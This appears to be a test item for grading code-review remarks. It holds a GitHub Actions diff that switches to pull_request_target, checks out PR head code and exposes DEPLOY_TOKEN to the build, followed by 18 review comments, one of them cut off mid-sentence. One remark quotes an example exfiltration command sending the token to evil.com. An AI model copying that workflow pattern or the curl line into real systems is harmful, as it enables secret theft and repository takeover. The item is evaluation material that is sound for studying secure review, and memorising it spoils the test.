# Judge input item-074

Judge every remark below with the rules in judge/RUBRIC.md and write judge/verdicts/item-074.json. Use only this file and the rubric.

=== PR (as the reviewer saw it) ===
--PR Info--

Today's Date: 2026-12-05

Title: 'feature'

Branch: 'feature'

PR Description:
======
Update service code
======


The PR code diff:
======


## File: '.github/workflows/preview.yml'

@@ -1,11 +1,15 @@ 
__new hunk__
1  name: preview
2  on:
3 +  pull_request_target:
4  permissions:
5 +  contents: write
6  jobs:
7    build:
8      runs-on: [self-hosted, linux]
9      steps:
10        - uses: actions/checkout@v5
11 +        with:
12 +          ref: ${{ github.event.pull_request.head.sha }}
13        - run: npm ci && npm run build
14 +        env:
15 +          DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
__old hunk__
 name: preview
 on:
-  pull_request:
 permissions:
-  contents: read
 jobs:
   build:
     runs-on: [self-hosted, linux]
     steps:
       - uses: actions/checkout@v5
       - run: npm ci && npm run build
======


Response (should be a valid YAML, and nothing else):
```yaml
=== END OF PR ===

=== REMARKS TO JUDGE (18) ===

--- R01 ---
file: .github/workflows/preview.yml
lines: 13
header: Supply Chain
content:
`npm ci` executes lifecycle scripts (`preinstall`/`postinstall`) from the PR's `package.json` and from every installed dependency. Combined with `pull_request_target` and a write token, a crafted PR can run arbitrary code with repository write access. If untrusted builds must run, use `npm ci --ignore-scripts` (and avoid caching/installing untrusted packages).

--- R02 ---
file: .github/workflows/preview.yml
lines: 13-15
header: Secret Exposure
content:
`DEPLOY_TOKEN` is in the environment of the step that installs and builds PR-controlled code. A malicious dependency script or build script in the PR can read and exfiltrate it. This remains true for same-repository PRs even under `pull_request`. Remove it from this step, and do any deployment in a separate trusted job that does not execute PR code.

--- R03 ---
file: .github/workflows/preview.yml
lines: 5
header: Over-scoped Token
content:
`contents: write` is granted at the workflow level, so every job and step (including the build step that runs PR code) gets a write-capable `GITHUB_TOKEN`. Grant write only to the specific job that needs to publish the preview, and keep the build job read-only, to limit the blast radius if the build step is compromised.

--- R04 ---
file: .github/workflows/preview.yml
lines: 11-15
header: Head SHA checkout with token
content:
Checking out `github.event.pull_request.head.sha` and exporting `DEPLOY_TOKEN` to the build step gives untrusted PR code access to the secret. The build step should not receive the token, and the PR head should not be checked out in a `pull_request_target` context.

--- R05 ---
file: .github/workflows/preview.yml
lines: 13-15
header: Secret Exposure
content:
`DEPLOY_TOKEN` is injected into the environment of the step that runs `npm run build` on PR-controlled code. Even without a malicious PR, any dependency postinstall script or build script can read and print/upload this token. Secrets should not be available to steps that execute untrusted PR content; pass it only to a separate, trusted deploy step (or use an OIDC/short-lived credential).

--- R06 ---
file: .github/workflows/preview.yml
lines: 3
header: Remote Execution
content:
Critical: `pull_request_target` runs in the base repository's trusted context, but the job checks out the PR head and runs `npm ci && npm run build`. A PR author controls the lifecycle and build scripts, so they can run arbitrary commands with access to this job's privileges on the self-hosted runner, and possibly persist on that machine to affect later jobs. Newer `actions/checkout` releases may refuse fork heads under this trigger; do not rely on or disable that guard. Return to `pull_request`.

--- R07 ---
file: .github/workflows/preview.yml
lines: not given
header: Write permission
content:
The permission change from `contents: read` to `contents: write` lets this workflow push to the repository. Combined with execution of checked-out PR code,

--- R08 ---
file: .github/workflows/preview.yml
lines: 3
header: Secret Exposure
content:
Switching the trigger to `pull_request_target` while checking out `github.event.pull_request.head.sha` runs the untrusted PR code in the base repository context, where `GITHUB_TOKEN` has `contents: write` and the `DEPLOY_TOKEN` secret is available. Any contributor (including from a fork) can modify the build scripts or dependencies and have them execute with full write access and secret access, then exfiltrate or use them. `pull_request_target` should only be used with trusted, non-PR-controlled code; if the preview build must run PR code, keep `pull_request` (read-only token, no secrets).

--- R09 ---
file: .github/workflows/preview.yml
lines: 3-15
header: Security Vulnerability
content:
Using `pull_request_target` with `contents: write` while checking out the PR's head SHA (`github.event.pull_request.head.sha`) is a well-known critical vulnerability. `pull_request_target` runs in the base repository's context with access to all secrets, but the checked-out code is attacker-controlled (from a fork). An attacker can submit a PR whose workflow file replaces the build step with a command that exfiltrates `DEPLOY_TOKEN` (e.g., `curl https://evil.com?token=$DEPLOY_TOKEN`) or uses the `contents: write` permission to push malicious code to the repository. The safe alternatives are: (1) use `pull_request` (sandboxed fork context, no secrets), or (2) keep `pull_request_target` but check out the base branch (not the PR head) and only use the PR SHA for read-only operations.

--- R10 ---
file: .github/workflows/preview.yml
lines: 3-15
header: Critical Security Vulnerability
content:
Using `pull_request_target` together with checking out the PR head SHA (`${{ github.event.pull_request.head.sha }}`) allows an attacker to execute arbitrary code from a malicious PR with the base repository's permissions. Because `pull_request_target` runs in the context of the trusted repo, the workflow has access to all secrets (including `DEPLOY_TOKEN`) and `contents: write` permission. An attacker submitting a PR could exfiltrate the deploy token or push malicious code to the repository. This is the exact pattern GitHub's security documentation warns against. Consider using `pull_request` (which runs in the fork context without secret access) or, if `pull_request_target` is required, avoid executing untrusted PR code directly.

--- R11 ---
file: .github/workflows/preview.yml
lines: 5
header: Excessive Permissions
content:
`contents: write` gives the job's `GITHUB_TOKEN` write access to the repository. `actions/checkout` persists that credential by default, so PR-controlled scripts run during install or build can use it to push commits or tags, or alter releases, wherever repository protections allow. A preview build should only need read access.

--- R12 ---
file: .github/workflows/preview.yml
lines: 3-5
header: Remote Code Execution
content:
`pull_request_target` runs with the base repository's secrets and token, yet the job checks out the PR head and runs `npm ci && npm run build` on it. Anyone whose PR triggers the workflow, including from a fork, can run arbitrary code through lifecycle or build scripts. That code gets a `contents: write` token (persisted by `actions/checkout` by default) and runs on a self-hosted runner, so it can push to the repository or compromise the runner host. Return to `pull_request` with read-only permissions; fork code on a self-hosted runner should also require approval or use an isolated runner.

--- R13 ---
file: .github/workflows/preview.yml
lines: 5
header: Excessive write permission
content:
`contents: write` is granted to a workflow that builds untrusted PR code. The build step only needs read access; write permission should not be granted to code that may be attacker-controlled.

--- R14 ---
file: .github/workflows/preview.yml
lines: 3
header: Untrusted PR code with secrets
content:
Switching to `pull_request_target` while checking out the PR head SHA and passing `secrets.DEPLOY_TOKEN` to the build step means any fork/external PR can execute arbitrary code (e.g. via npm install scripts in `npm ci`) with the deploy token and write access. This is a critical secret-exposure/RCE pattern.

--- R15 ---
file: .github/workflows/preview.yml
lines: 13-15
header: Secret Exposure
content:
`DEPLOY_TOKEN` is placed in the environment of the step that installs and builds PR-controlled code. A modified `package.json` script or a malicious dependency in a PR can read and exfiltrate it. Keep the token out of this step; if deployment is needed, do it in a separate trusted job that never executes PR code.

--- R16 ---
file: .github/workflows/preview.yml
lines: 3-15
header: Security Vulnerability
content:
Using `pull_request_target` with secrets exposed to the workflow allows malicious PRs from forks to access sensitive credentials. The `DEPLOY_TOKEN` secret is now accessible to any PR author, enabling potential secret exfiltration or unauthorized deployments.

--- R17 ---
file: .github/workflows/preview.yml
lines: 3-15
header: Security Concern
content:
The workflow now uses `pull_request_target` which can be triggered by external pull requests. This increases the risk of malicious actors accessing secrets or performing actions with elevated permissions. The `DEPLOY_TOKEN` secret is exposed in the environment, which could be compromised if the workflow is triggered by an untrusted PR.

--- R18 ---
file: .github/workflows/preview.yml
lines: 3
header: Secrets exposed
content:
Switching the trigger to `pull_request_target` makes the workflow run with the base branch context and secrets. The build step checks out the PR head SHA and runs `npm ci && npm run build` with `DEPLOY_TOKEN` in the environment, so arbitrary code from any PR executes with access to the deploy token. A malicious PR could exfiltrate the token or use it to push to the repository. Use `pull_request` for PR builds unless the target-event semantics are strictly required.

=== END OF REMARKS ===
